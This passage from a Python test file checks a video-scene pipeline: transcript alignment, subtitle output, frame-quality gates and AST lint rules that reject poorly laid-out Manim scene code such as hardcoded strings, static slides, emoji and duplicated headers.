    bp = SceneBlueprint(
        brief_id="brief-1",
        scene_id="eval_scene",
        visual_style=VisualStyle.MANIM_TECHNICAL,
        aspect_profile=AspectProfile.LANDSCAPE_16X9,
        beats=(
            SceneBeatSpec(beat_id="z_intro", string_keys=("k1",), visual_intent="Hook"),
            SceneBeatSpec(beat_id="a_outro", string_keys=("k2",), visual_intent="End"),
        ),
        target_duration_seconds=8.0,
    )
    pack = _make_script_pack(
        "en-US",
        narration_beats={
            "a_outro": "real-world JAX tuning",
            "z_intro": "Traditional evals run",
        },
    )
    asr = AlignmentTrack(
        locale="en-US",
        words=(
            WordTiming(word="Traditional", start=0.0, end=0.8),
            WordTiming(word="evils", start=0.8, end=1.4),
            WordTiming(word="run", start=1.4, end=2.0),
            WordTiming(word="real", start=3.0, end=3.5),
            WordTiming(word="-world", start=3.5, end=4.0),
            WordTiming(word="JIAX", start=4.0, end=5.0),
            WordTiming(word="tuning", start=5.0, end=6.0),
        ),
        total_duration_seconds=8.0,
    )
    proj = project_script_alignment(bp, pack, asr)
    assert [w.word for w in proj.words] == [
        "Traditional",
        "evals",
        "run",
        "real-world",
        "JAX",
        "tuning",
    ]
    assert [(s.beat_id, s.start_seconds, s.end_seconds) for s in proj.beat_spans] == [
        ("z_intro", 0.0, 3.0),
        ("a_outro", 3.0, 8.0),
    ]
    srt = srt_from_alignment(proj)
    assert "Traditional evals run real-world JAX tuning" in srt
    assert "evils" not in srt and "JIAX" not in srt and "real -world" not in srt

    # 2. Gate A catches long tpad tail clones and chrome-only footer blank frames.
    footer_only = FrameTelemetry(
        frame_index=1,
        timestamp_seconds=6.0,
        boxes=(BoundingBox(x_min=0.1, y_min=0.85, x_max=0.9, y_max=0.95, label="footer:CC"),),
    )
    rep_a = evaluate_gate_a(
        (footer_only,),
        scene_duration_seconds=10.0,
        alignment_duration_seconds=10.0,
        raw_video_duration_seconds=6.0,
    )
    assert rep_a.passed is False
    joined_a = "\n".join(rep_a.violations)
    assert (
        "max_tpad_seconds" in joined_a and "stage.hold_until(clock.beat_end(beat_id))" in joined_a
    )
    assert "clear_beat()" in joined_a and rep_a.blank_frames == (1,)

    # 3. Stage & i18n AST lint accepts clean BeatStage scenes and blocks all 4 defect classes.
    clean_stage = (
        "from __future__ import annotations\n"
        "from manim import Scene\n"
        "from lucidia_manim_kit import (\n"
        "    BeatStage, architecture_dag, feature_cards, load_scene_workspace, safe_text,\n"
        ")\n"
        "class OkScene(Scene):\n"
        "    def construct(self) -> None:\n"
        "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        "        st = BeatStage(self, layout=lyt, font_profile=fnt)\n"
        "        d = architecture_dag(\n"
        "            [('n1', s.get('b1_node'))], [], layout=lyt, font_profile=fnt\n"
        "        )\n"
        "        c = feature_cards(\n"
        "            [(s.get('b2_card_h'), s.get('b2_card_b'))], layout=lyt, font_profile=fnt\n"
        "        )\n"
        "        st.present(d, header=s.get('b1_title'))\n"
        "        st.spotlight(d)\n"
        "        st.hold(clk.spend_beat('z_intro'))\n"
        "        st.present(c, header=safe_text(s.get('b2_title'), layout=lyt, font_profile=fnt))\n"
        "        st.hold(clk.spend_remaining())\n"
    )
    ok_keys = ("b1_title", "b1_node", "b2_title", "b2_card_h", "b2_card_b")
    assert lint_scene_candidate(
        clean_stage, VisualStyle.MANIM_TECHNICAL, allowed_string_keys=ok_keys
    ).passed
    # Multi-beat BeatStage with >= 2 present() + hold/hold_until() and 0 motion fails with [L<n>].
    static_slides = (
        "from __future__ import annotations\n"
        "from manim import Scene\n"
        "from lucidia_manim_kit import BeatStage, feature_cards, load_scene_workspace\n"
        "class StaticSlides(Scene):\n"
        "    def construct(self) -> None:\n"
        "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        "        st = BeatStage(self, layout=lyt, font_profile=fnt)\n"
        "        c1 = feature_cards([(s.get('a1'), s.get('b1'))], layout=lyt, font_profile=fnt)\n"
        "        c2 = feature_cards([(s.get('a2'), s.get('b2'))], layout=lyt, font_profile=fnt)\n"
        "        st.present(c1, header=s.get('t1'))\n"
        "        st.hold(clk.spend_beat('z_intro'))\n"
        "        st.present(c2, header=s.get('t2'))\n"
        "        st.hold_until(clk.total_duration)\n"
    )
    rep_static = lint_scene_candidate(
        static_slides,
        VisualStyle.MANIM_TECHNICAL,
        allowed_string_keys=("t1", "a1", "b1", "t2", "a2", "b2"),
    )
    assert not rep_static.passed
    assert any(
        iss.startswith("[L12]") and "static present() + hold/hold_until() slides" in iss
        for iss in rep_static.issues
    )
    # Non-trailing clear_beat followed by hold_until(clock.total_duration) passes lint.
    clear_then_hold = (
        clean_stage + "        st.clear_beat()\n        st.hold_until(clk.total_duration)\n"
    )
    assert lint_scene_candidate(
        clear_then_hold, VisualStyle.MANIM_TECHNICAL, allowed_string_keys=ok_keys
    ).passed

    bad_stage = (
        "from manim import Scene\n"
        "from lucidia_manim_kit import (\n"
        "    BeatStage, architecture_dag, attribution_footer, feature_cards,\n"
        "    load_scene_workspace, safe_text,\n"
        ")\n"
        "class BadStageScene(Scene):\n"
        "    def construct(self) -> None:\n"
        "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        "        st = BeatStage(self, layout=lyt, font_profile=fnt)\n"
        "        self.add(attribution_footer('CC', layout=lyt, font_profile=fnt))\n"
        "        t = safe_text('Hardcoded Title', layout=lyt, font_profile=fnt)\n"
        "        c = feature_cards([('Card One', 'Body Text')], layout=lyt, font_profile=fnt)\n"
        "        d = architecture_dag([('n1', 'Node Label')], [], layout=lyt, font_profile=fnt)\n"
        "        with st.present(s.get('k1'), header='Inline Header'):\n"
        "            st.hold(clk.spend_beat('z_intro'))\n"
        "        st.present('raw string')\n"
        "        st.clear_beat()\n"
    )
    rep_l = lint_scene_candidate(
        bad_stage, VisualStyle.MANIM_TECHNICAL, allowed_string_keys=("k1", "k2")
    )
    joined_l = "\n".join(rep_l.issues)
    assert not rep_l.passed
    for expected in (
        "with stage.present",
        "requires a Manim mobject",
        "Do NOT call stage.clear_beat()",
        "Do NOT call attribution_footer",
        "'Hardcoded Title'",
        "'Card One'",
        "'Node Label'",
        "'Inline Header'",
    ):
        assert expected in joined_l, f"Missing {expected!r} in:\n{joined_l}"

    # 4. Strict DAG/card shape lint rejects bad shapes/mobjects/float edges, allows int edges.
    bad_shapes = (
        "from manim import Scene\n"
        "from lucidia_manim_kit import (\n"
        "    architecture_dag, feature_cards, load_scene_workspace, safe_text,\n"
        ")\n"
        "class BadShapes(Scene):\n"
        "    def construct(self) -> None:\n"
        "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        "        lbl = safe_text(s.get('k1'), layout=lyt, font_profile=fnt)\n"
        "        feature_cards(['only_one'], layout=lyt, font_profile=fnt)\n"
        "        architecture_dag(\n"
        "            [('a', safe_text(s.get('k1'), layout=lyt, font_profile=fnt))],\n"
        "            [('a', 1.5)],\n"
        "            layout=lyt,\n"
        "            font_profile=fnt,\n"
        "        )\n"
        "        feature_cards([(s.get('k1'), s.get('k1'))], layout=lyt, font_profile=fnt)\n"
    )
    rep_s = lint_scene_candidate(
        bad_shapes, VisualStyle.MANIM_TECHNICAL, allowed_string_keys=("k1", "k2")
    )
    joined_s = "\n".join(rep_s.issues)
    assert not rep_s.passed
    for expected in (
        "items must be 2-tuples of strings",
        "not Manim mobjects",
        "edges=...) endpoints must be node_id strings or integer node indices",
        "repeat the same value",
    ):
        assert expected in joined_s, f"Missing {expected!r} in:\n{joined_s}"
    # PR #46: Confirm plain-str DAG nodes and integer edge indices pass lint cleanly.
    ok_dag = (
        "from manim import Scene\n"
        "from lucidia_manim_kit import architecture_dag, load_scene_workspace\n"
        "class OkDag(Scene):\n"
        "    def construct(self) -> None:\n"
        "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        "        architecture_dag([s.get('k1'), s.get('k2')], [(0, 1)], "
        "layout=lyt, font_profile=fnt)\n"
    )
    assert lint_scene_candidate(
        ok_dag, VisualStyle.MANIM_TECHNICAL, allowed_string_keys=("k1", "k2")
    ).passed


# Verify universal emoji-literal and center-anchored arrow AST lint (PR #24).
def test_pr24_emoji_and_arrow_center_lint() -> None:
    """Confirm emojis and `.get_center()` Arrow endpoints fail while edge anchors pass."""
    from src.studio.scene_linter import lint_scene_candidate

    bad_src = (
        "from manim import Arrow, Circle, DoubleArrow, Scene, Text\n"
        "class EmojiArrowBad(Scene):\n"
        "    def construct(self) -> None:\n"
        "        a, b = Circle(), Circle()\n"
        "        self.add(Text('\u2705 \U0001f552'), Arrow(a.get_center(), b.get_center()))\n"
        "        self.add(DoubleArrow(start=a.get_center(), end=b.get_left()))\n"
    )
    rep_bad = lint_scene_candidate(bad_src, VisualStyle.MANIM_TECHNICAL)
    joined_bad = "\n".join(rep_bad.issues)
    assert not rep_bad.passed
    assert "emoji/pictograph" in joined_bad
    assert joined_bad.count(".get_center()") == 2

    ok_src = (
        "from manim import Arrow, Circle, Scene\n"
        "class ArrowOk(Scene):\n"
        "    def construct(self) -> None:\n"
        "        a, b = Circle(), Circle()\n"
        "        self.add(Arrow(a.get_right(), b.get_left(), buff=0.18))\n"
    )
    assert lint_scene_candidate(ok_src, VisualStyle.MANIM_TECHNICAL).passed


# Verify PR #26.1 core integrity fixes: beat order, SequenceMatcher QA, SceneBeatSpec, Gate A.
def test_pr26_1_core_integrity_and_escalation() -> None:
    """Confirm Milestone 26.1 contracts across locale_pack, audio_qa, models, and pixel_qa."""
    # 1. LocalizedScriptPack preserves narration_beats insertion order while keeping strings sorted.
    profile = resolve_locale_font_profile("en-US")
    ordered_pack = LocalizedScriptPack(
        brief_id="brief-order",
        locale="en-US",
        script_direction=profile.direction,
        font_family=profile.font_family,
        code_font_family=profile.code_font_family,
        visual_qa_supported=profile.visual_qa_supported,
        strings={"z.title": "Last Key", "a.title": "First Key"},
        narration_beats={
            "z_hook": "First beat spoken.",
            "a_body": "Second beat spoken.",
            "m_outro": "Third beat spoken.",
        },
        phonetic_glossary=(),
        title="Ordering Check",
        description="Checks beat order preservation.",
        hashtags=("#Lucidia",),
        cc_by_attribution_footer="CC-BY-4.0",
    )
    assert list(ordered_pack.strings.keys()) == ["a.title", "z.title"]
    assert list(ordered_pack.narration_beats.keys()) == ["z_hook", "a_body", "m_outro"]
    bp = _make_blueprint()
    review_md = render_hitl_gate2_review_markdown(ordered_pack, bp)
    beats_section = review_md.split("## Narration Beats", maxsplit=1)[1].split(
        "## Storyboard Beats", maxsplit=1
    )[0]
    assert beats_section.index("z_hook") < beats_section.index("a_body")
    assert beats_section.index("a_body") < beats_section.index("m_outro")
    with pytest.raises(ValidationError):
        LocalizedScriptPack(
            brief_id="brief-dup",
            locale="en-US",
            script_direction=profile.direction,
            font_family=profile.font_family,
            code_font_family=profile.code_font_family,
            visual_qa_supported=profile.visual_qa_supported,
            strings={"a": "one"},
            narration_beats={"beat-1": "first", " beat-1 ": "dup"},
            phonetic_glossary=(),
            title="Dup",
            description="Dup",
            hashtags=(),
            cc_by_attribution_footer="CC-BY-4.0",
        )

    # 2. score_transcript_alignment uses ordered SequenceMatcher alignment, failing scrambled ASR.
    scrambled = score_transcript_alignment(
        "one two three four five six",
        "six five four three two one",
    )
    assert scrambled.passed is False
    assert scrambled.recall < 0.55

    # 3. SceneBeatSpec supports optional visual_archetype and camera_action while forbidding extras.
    default_beat = SceneBeatSpec(beat_id="b0", string_keys=(), visual_intent="Default")
    assert default_beat.visual_archetype is None
    assert default_beat.camera_action is None
    choreo_beat = SceneBeatSpec(
        beat_id="b1",
        string_keys=("a.title",),
        visual_intent="Zoom into cards",
        visual_archetype="cards",
        camera_action="focus_zoom",
    )
    assert choreo_beat.visual_archetype == "cards"
    assert choreo_beat.camera_action == "focus_zoom"
    with pytest.raises(ValidationError):
        SceneBeatSpec.model_validate(
            {
                "beat_id": "b2",
                "string_keys": (),
                "visual_intent": "Bad",
                "visual_archetype": "unknown_archetype",
            }
        )

    # 4. Gate A flags empty containers (explicit or bare large shapes) and allows populated ones.
    empty_rep = evaluate_gate_a(
        [
            FrameTelemetry(
                frame_index=0,
                timestamp_seconds=0.0,
                boxes=(
                    BoundingBox(
                        x_min=0.10, y_min=0.10, x_max=0.35, y_max=0.30, label="RoundedRectangle"
                    ),
                    BoundingBox(
                        x_min=0.50,
                        y_min=0.10,
                        x_max=0.75,
                        y_max=0.30,
                        label="empty_container:Card",
                    ),
                    BoundingBox(x_min=0.80, y_min=0.10, x_max=0.85, y_max=0.14, label="Square"),
                ),
                frame_hash="e0",
                active_pixel_ratio=0.25,
            )
        ],
        scene_duration_seconds=5.0,
        alignment_duration_seconds=5.0,
    )
    assert empty_rep.passed is False
    assert any(
        "Empty container shape(s) detected on frames: [0]" in v for v in empty_rep.violations
    )
    assert "frame 0:RoundedRectangle" in "\n".join(empty_rep.violations)
    assert "frame 0:empty_container:Card" in "\n".join(empty_rep.violations)
    assert "Square" not in "\n".join(empty_rep.violations)

    populated_rep = evaluate_gate_a(
        [
            FrameTelemetry(
                frame_index=0,
                timestamp_seconds=0.0,
                boxes=(
                    BoundingBox(
                        x_min=0.10, y_min=0.10, x_max=0.40, y_max=0.40, label="RoundedRectangle"
                    ),
                    BoundingBox(
                        x_min=0.14, y_min=0.24, x_max=0.36, y_max=0.25, label="divider:Line"
                    ),
                ),
                frame_hash="p0",
                active_pixel_ratio=0.25,
            )
        ],
        scene_duration_seconds=5.0,
        alignment_duration_seconds=5.0,
    )
    assert populated_rep.passed is True

    # 5. Gate A catches divider lines slicing through text/tex/code_card even at low IoU.
    divider_hit_rep = evaluate_gate_a(
        [
            FrameTelemetry(
                frame_index=0,
                timestamp_seconds=0.0,
                boxes=(
                    BoundingBox(
                        x_min=0.10, y_min=0.25, x_max=0.80, y_max=0.255, label="divider:Line"
                    ),
                    BoundingBox(
                        x_min=0.20, y_min=0.20, x_max=0.60, y_max=0.30, label="text:Heading"
                    ),
                ),
                frame_hash="d0",
                active_pixel_ratio=0.25,
            ),
            FrameTelemetry(
                frame_index=1,
                timestamp_seconds=2.5,
                boxes=(
                    BoundingBox(
                        x_min=0.10, y_min=0.40, x_max=0.80, y_max=0.405, label="divider:DashedLine"
                    ),
                    BoundingBox(x_min=0.20, y_min=0.35, x_max=0.70, y_max=0.55, label="code_card"),
                ),
                frame_hash="d1",
                active_pixel_ratio=0.30,
            ),
        ],
        scene_duration_seconds=5.0,
        alignment_duration_seconds=5.0,
    )
    assert divider_hit_rep.passed is False
    assert divider_hit_rep.overlapping_frames == (0, 1)
    assert any(
        "Divider line intersects text on frames: [0, 1]" in v for v in divider_hit_rep.violations
    )

    # Touching only within the 0.002 outer border inset does not false-positive.
    divider_edge_ok = evaluate_gate_a(
        [
            FrameTelemetry(
                frame_index=0,
                timestamp_seconds=0.0,
                boxes=(
                    BoundingBox(
                        x_min=0.10, y_min=0.20, x_max=0.80, y_max=0.201, label="divider:Line"
                    ),
                    BoundingBox(x_min=0.20, y_min=0.20, x_max=0.60, y_max=0.30, label="tex:E=mc^2"),
                ),
                frame_hash="ok0",
                active_pixel_ratio=0.25,
            )
        ],
        scene_duration_seconds=5.0,
        alignment_duration_seconds=5.0,
    )
    assert divider_edge_ok.passed is True


# Verify R3 Check A (header-vs-body), Check B (cross-beat recycling), and false-positive guards.
def test_r3_duplicate_header_body_recycling_and_false_positive_guards() -> None:
    """Confirm `lint_stage_and_i18n` rejects R3 duplicates/recycling without false positives."""
    from src.studio.scene_stage_lint import lint_stage_and_i18n

    hdr_imports = (
        "from __future__ import annotations\n"
        "from manim import Circle, FadeIn, Group, MovingCameraScene, VDict\n"
        "from lucidia_manim_kit import (\n"
        "    CameraStage, animate_flow, architecture_dag, barrier_split, code_card,\n"
        "    feature_cards, highlight_code_lines, load_scene_workspace, lucide_icon,\n"
        "    mini_bar_chart, morph_beat, safe_text, spotlight_sequence,\n"
        ")\n"
    )

    # 1. Check A: direct, literal, aliased, and builder-label header-vs-body duplication.
    dup_cases = [
        (
            "direct_key",
            "        c = feature_cards(\n"
            "            [(s.get('k_hdr'), s.get('k_b'))], layout=lyt, font_profile=fnt\n"
            "        )\n"
            "        st.present(c, header=s.get('k_hdr'))\n",
        ),
        (
            "aliased_safe_text",
            "        hdr = safe_text(s.get('k_hdr'), layout=lyt, font_profile=fnt)\n"
            "        d = architecture_dag(\n"
            "            [('n1', s.get('k_hdr'))], [], layout=lyt, font_profile=fnt\n"
            "        )\n"
            "        st.present(d, header=hdr)\n",
        ),
        (
            "barrier_split_label",
            "        sp = barrier_split(\n"
            "            s.get('k_hdr'), [s.get('k_b')], s.get('k_r'), [s.get('k_rb')],\n"
            "            layout=lyt, font_profile=fnt,\n"
            "        )\n"
            "        st.present(sp, header=s.get('k_hdr'))\n",
        ),
        (
            "mini_bar_chart_label",
            "        ch = mini_bar_chart([(s.get('k_hdr'), 1.0)], layout=lyt, font_profile=fnt)\n"
            "        st.present(ch, header=s.get('k_hdr'))\n",
        ),
        (
            "literal_dup",
            "        t = safe_text('Shared Title!', layout=lyt, font_profile=fnt)\n"
            "        st.present(t, header='  shared title  ')\n",
        ),
    ]
    for label, body in dup_cases:
        src = (
            hdr_imports
            + "class DupScene(MovingCameraScene):\n    def construct(self) -> None:\n"
            + "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
            + "        st = CameraStage(self, layout=lyt, font_profile=fnt)\n"
            + body
            + "        st.hold_until(clk.total_duration)\n"
        )
        issues = lint_stage_and_i18n(ast.parse(src))
        assert any("Duplicate header-vs-body" in iss for iss in issues), (
            f"{label} missing Duplicate header-vs-body in {issues}"
        )

    # 2. Check B: cross-beat recycling across Beat 1 -> Beat 2 via present() and morph_beat().
    recycle_present = (
        hdr_imports
        + "class RecyclePresent(MovingCameraScene):\n    def construct(self) -> None:\n"
        + "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        + "        st = CameraStage(self, layout=lyt, font_profile=fnt)\n"
        + "        c1 = feature_cards(\n"
        + "            [(s.get('b1_h'), s.get('b1_b'))], layout=lyt, font_profile=fnt\n"
        + "        )\n"
        + "        st.present(c1, header=s.get('b1_t'))\n"
        + "        st.hold(clk.spend_beat('b1'))\n"
        + "        c2 = feature_cards(\n"
        + "            [(s.get('b2_h'), s.get('b1_b'))], layout=lyt, font_profile=fnt\n"
        + "        )\n"
        + "        st.present(c2, header=s.get('b2_t'))\n"
        + "        st.hold_until(clk.total_duration)\n"
    )
    rep_rec = lint_stage_and_i18n(ast.parse(recycle_present))
    assert any("Recycled text (strings.get('b1_b')) in Beat 2" in iss for iss in rep_rec)

    recycle_morph = (
        hdr_imports
        + "class RecycleMorph(MovingCameraScene):\n    def construct(self) -> None:\n"
        + "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        + "        st = CameraStage(self, layout=lyt, font_profile=fnt)\n"
        + "        m1 = safe_text(s.get('b1_b'), layout=lyt, font_profile=fnt)\n"
        + "        st.present(m1, header=s.get('b1_t'))\n"
        + "        m2 = safe_text('Fresh label', layout=lyt, font_profile=fnt)\n"
        + "        morph_beat(st, m1, m2, header=s.get('b1_t'))\n"
        + "        st.hold_until(clk.total_duration)\n"
    )
    rep_morph = lint_stage_and_i18n(ast.parse(recycle_morph))
    assert any("Recycled text (strings.get('b1_t')) in Beat 2" in iss for iss in rep_morph)

    # 3. False-positive avoidance: morph_beat outgoing, dock_and_zoom primary, if/else.
    clean_fp = (
        hdr_imports
        + "class CleanFalsePositiveAvoidance(MovingCameraScene):\n"
        + "    def construct(self) -> None:\n"
        + "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        + "        st = CameraStage(\n"
        + "            self, layout=lyt, font_profile=fnt, attribution_text='b1_title'\n"
        + "        )\n"
        + "        if lyt.aspect_profile == 'PORTRAIT_9X16':\n"
        + "            b1_mob = feature_cards(\n"
        + "                [(s.get('b1_c'), s.get('b1_d'))], layout=lyt, font_profile=fnt, cols=1\n"
        + "            )\n"
        + "        else:\n"
        + "            b1_mob = feature_cards(\n"
        + "                [(s.get('b1_c'), s.get('b1_d'))], layout=lyt, font_profile=fnt, cols=2\n"
        + "            )\n"
        + "        st.present(b1_mob, header=s.get('b1_title'))\n"
        + "        st.spotlight_sequence(b1_mob, cue_times=[0.2])\n"
        + "        st.hold_until(clk.beat_end('b1'))\n"
        + "        dag = architecture_dag(\n"
        + "            [('b1_title', s.get('b2_n1')), ('b2_n2_id', s.get('b2_n2'))],\n"
        + "            [('b1_title', 'b2_n2_id')],\n"
        + "            layout=lyt,\n"
        + "            font_profile=fnt,\n"
        + "        )\n"
        + "        st.morph_beat(b1_mob, dag, header=s.get('b2_title'))\n"
        + "        animate_flow(st, dag)\n"
        + "        detail = code_card('b1_title = 1', layout=lyt, font_profile=fnt)\n"
        + "        st.dock_and_zoom(dag, detail)\n"
        + "        highlight_code_lines(st, detail, [(1, 1)])\n"
        + "        vd = VDict([('b1_title', Circle())])\n"
        + "        self.play(FadeIn(vd['b1_title']))\n"
        + "        ic = lucide_icon('clock')\n"
        + "        self.add(ic)\n"
        + "        st.hold_until(clk.total_duration)\n"
    )
    assert lint_stage_and_i18n(ast.parse(clean_fp)) == []

    # 4. Standalone & stage motion calls satisfy multi-beat motion lint without false [L<n>] fails.
    for motion_stmt in (
        "        animate_flow(st, dag)\n",
        "        st.animate_flow(dag)\n",
        "        highlight_code_lines(st, cc, [(1, 1)])\n",
        "        st.highlight_code_lines(cc, [(1, 1)])\n",
        "        spotlight_sequence(st, cards)\n",
        "        st.spotlight_sequence(cards)\n",
    ):
        multi_src = (
            hdr_imports
            + "class MotionRecog(MovingCameraScene):\n    def construct(self) -> None:\n"
            + "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
            + "        st = CameraStage(self, layout=lyt, font_profile=fnt)\n"
            + "        dag = architecture_dag(\n"
            + "            [('a', s.get('b1_a'))], [], layout=lyt, font_profile=fnt\n"
            + "        )\n"
            + "        cc = code_card('x = 1', layout=lyt, font_profile=fnt)\n"
            + "        cards = feature_cards(\n"
            + "            [(s.get('b2_h'), s.get('b2_b'))], layout=lyt, font_profile=fnt\n"
            + "        )\n"
            + "        st.present(dag, header=s.get('b1_t'))\n"
            + motion_stmt
            + "        st.hold_until(clk.beat_end('b1'))\n"
            + "        st.present(cards, header=s.get('b2_t'))\n"
            + "        st.hold_until(clk.total_duration)\n"
        )
        assert lint_stage_and_i18n(ast.parse(multi_src)) == []

    # Standalone & method morph_beat also count as real motion for multi-beat scenes.
    for morph_stmt in (
        "        morph_beat(st, dag, cards, header=s.get('b2_t'))\n",
        "        st.morph_beat(dag, cards, header=s.get('b2_t'))\n",
    ):
        morph_multi = (
            hdr_imports
            + "class MorphMotion(MovingCameraScene):\n    def construct(self) -> None:\n"
            + "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
            + "        st = CameraStage(self, layout=lyt, font_profile=fnt)\n"
            + "        dag = architecture_dag(\n"
            + "            [('a', s.get('b1_a'))], [], layout=lyt, font_profile=fnt\n"
            + "        )\n"
            + "        cards = feature_cards(\n"
            + "            [(s.get('b2_h'), s.get('b2_b'))], layout=lyt, font_profile=fnt\n"
            + "        )\n"
            + "        st.present(dag, header=s.get('b1_t'))\n"
            + "        st.hold_until(clk.beat_end('b1'))\n"
            + morph_stmt
            + "        st.hold_until(clk.total_duration)\n"
        )
        assert lint_stage_and_i18n(ast.parse(morph_multi)) == []


# Verify visual richness, Beat 2+ headers, Beat 1 callout safety, and dead-hold static lints.
def test_visual_richness_header_callout_and_dead_hold_lint() -> None:
    """Catch bare text beats, omitted headers, Beat 1 callout bugs, and dead static holds."""
    from src.studio.scene_stage_lint import lint_stage_and_i18n

    imports = (
        "from manim import DOWN, FadeIn, Group, MovingCameraScene\n"
        "from lucidia_manim_kit import (\n"
        "    CameraStage, architecture_dag, barrier_split, callout_pointer,\n"
        "    feature_cards, load_scene_workspace, lucide_icon, safe_text,\n"
        ")\n"
    )

    # 1. Bare text beats, omitted headers, and dead static holds fail on 3-beat scenes.
    bare_scene = (
        imports
        + "class BareScene(MovingCameraScene):\n    def construct(self) -> None:\n"
        + "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        + "        st = CameraStage(self, layout=lyt, font_profile=fnt)\n"
        + "        h1 = safe_text(s.get('b1_title'), layout=lyt, font_profile=fnt)\n"
        + "        st.present(h1)\n"
        + "        st.hold_until(clk.beat_end('b1_intro_hook'))\n"
        + "        b2 = Group(\n"
        + "            safe_text(s.get('b2_a'), layout=lyt, font_profile=fnt),\n"
        + "            safe_text(s.get('b2_b'), layout=lyt, font_profile=fnt),\n"
        + "        ).arrange(DOWN)\n"
        + "        st.present(b2)\n"
        + "        st.hold_until(clk.beat_end('b2_cmp'))\n"
        + "        b3 = safe_text(s.get('b3_only'), layout=lyt, font_profile=fnt)\n"
        + "        st.present(b3)\n"
        + "        st.hold_until(clk.total_duration)\n"
    )
    bare_issues = lint_stage_and_i18n(ast.parse(bare_scene))
    assert any("Beat 2 omits header=" in iss for iss in bare_issues)
    assert any("Beat 3 omits header=" in iss for iss in bare_issues)
    assert any("Beat 2 renders bare unstyled text" in iss for iss in bare_issues)
    assert any("Beat 3 renders bare unstyled text" in iss for iss in bare_issues)
    assert any("Dead static hold on Beat(s) 1, 2, 3" in iss for iss in bare_issues)

    # 2. Beat 1 callout_pointer duplicate headline key & default direction='up' icon overlap fail.
    bad_hook = (
        imports
        + "class BadHook(MovingCameraScene):\n    def construct(self) -> None:\n"
        + "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        + "        st = CameraStage(self, layout=lyt, font_profile=fnt)\n"
        + "        ic = lucide_icon('layers')\n"
        + "        headline = safe_text(s.get('b1_title'), layout=lyt, font_profile=fnt)\n"
        + "        hero = Group(ic, headline).arrange(DOWN)\n"
        + "        st.present(hero, cue_times=[0.2, 0.5])\n"
        + "        note = callout_pointer(\n"
        + "            headline, s.get('b1_title'), layout=lyt, font_profile=fnt\n"
        + "        )\n"
        + "        self.play(FadeIn(note))\n"
        + "        st.hold_until(clk.total_duration)\n"
    )
    hook_issues = lint_stage_and_i18n(ast.parse(bad_hook))
    assert any("duplicates Beat 1 string key 'b1_title'" in iss for iss in hook_issues)
    assert any("defaults to direction='up'" in iss for iss in hook_issues)

    # 3. Clean 3-beat rich scene with headers, framed components, safe Beat 1, and motion passes.
    rich_scene = (
        imports
        + "class RichScene(MovingCameraScene):\n    def construct(self) -> None:\n"
        + "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        + "        st = CameraStage(self, layout=lyt, font_profile=fnt)\n"
        + "        ic = lucide_icon('layers')\n"
        + "        headline = safe_text(s.get('b1_title'), layout=lyt, font_profile=fnt)\n"
        + "        hero = Group(ic, headline).arrange(DOWN)\n"
        + "        st.present(hero, cue_times=[0.2, 0.5])\n"
        + "        note = callout_pointer(\n"
        + "            headline, s.get('b1_note'), layout=lyt, font_profile=fnt, direction='down'\n"
        + "        )\n"
        + "        self.play(FadeIn(note))\n"
        + "        st.hold_until(clk.beat_end('b1_intro_hook'))\n"
        + "        sp = barrier_split(\n"
        + "            s.get('b2_lt'), [s.get('b2_lb')], s.get('b2_rt'), [s.get('b2_rb')],\n"
        + "            layout=lyt, font_profile=fnt, left_icon='alert', right_icon='check',\n"
        + "        )\n"
        + "        st.present(sp, header=s.get('b2_title'))\n"
        + "        st.spotlight_sequence(sp, cue_times=[1.2, 2.4])\n"
        + "        st.hold_until(clk.beat_end('b2_cmp'))\n"
        + "        dag = architecture_dag(\n"
        + "            [('n1', s.get('b3_n1')), ('n2', s.get('b3_n2'))],\n"
        + "            [('n1', 'n2')], layout=lyt, font_profile=fnt,\n"
        + "        )\n"
        + "        st.present(dag, header=s.get('b3_title'))\n"
        + "        st.animate_flow(dag, cue_times=[3.2])\n"
        + "        st.hold_until(clk.total_duration)\n"
    )
    assert lint_stage_and_i18n(ast.parse(rich_scene)) == []


# Verify barrier_split side title=body and left_title==right_title duplicate detection.
def test_barrier_split_side_duplicate_lint() -> None:
    """Catch `barrier_split` calls repeating a zone title inside its items or across sides."""
    from src.studio.scene_stage_lint import lint_stage_and_i18n

    imports = (
        "from manim import MovingCameraScene\n"
        "from lucidia_manim_kit import CameraStage, barrier_split, load_scene_workspace\n"
    )
    dup_right_src = (
        imports
        + "class DupRight(MovingCameraScene):\n    def construct(self) -> None:\n"
        + "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        + "        st = CameraStage(self, layout=lyt, font_profile=fnt)\n"
        + "        rt = s.get('b4_rt')\n"
        + "        sp = barrier_split(\n"
        + "            s.get('b4_lt'), [s.get('b4_lb')], rt, [rt],\n"
        + "            layout=lyt, font_profile=fnt, left_icon='alert', right_icon='check',\n"
        + "        )\n"
        + "        st.present(sp, header=s.get('b4_title'))\n"
        + "        st.hold_until(clk.total_duration)\n"
    )
    dup_r_issues = lint_stage_and_i18n(ast.parse(dup_right_src))
    assert any("right_title and right_items repeat" in iss for iss in dup_r_issues)

    dup_left_and_sides = (
        imports
        + "class DupLeftSides(MovingCameraScene):\n    def construct(self) -> None:\n"
        + "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        + "        st = CameraStage(self, layout=lyt, font_profile=fnt)\n"
        + "        sp = barrier_split(\n"
        + "            s.get('b2_same'), [s.get('b2_same')], s.get('b2_same'), [s.get('b2_rb')],\n"
